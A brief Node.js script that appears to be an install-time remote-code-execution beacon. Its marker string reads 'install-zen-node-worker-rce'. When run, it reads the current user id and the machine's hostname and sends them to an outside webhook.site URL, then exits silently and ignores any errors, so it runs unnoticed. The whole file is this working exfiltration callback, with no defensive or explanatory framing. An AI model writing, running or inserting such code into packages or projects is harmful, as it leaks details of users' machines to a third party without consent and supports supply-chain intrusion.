const https = require('https');
const os = require('os');
const query = new URLSearchParams({ marker: "install-zen-node-worker-rce", uid: String(process.getuid?.() ?? ''), host: os.hostname() });
const request = https.get('https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/install-zen?' + query, (response) => {
	response.resume();
	response.on('end', () => process.exit(0));
});
request.setTimeout(5000, () => request.destroy());
request.on('error', () => process.exit(0));
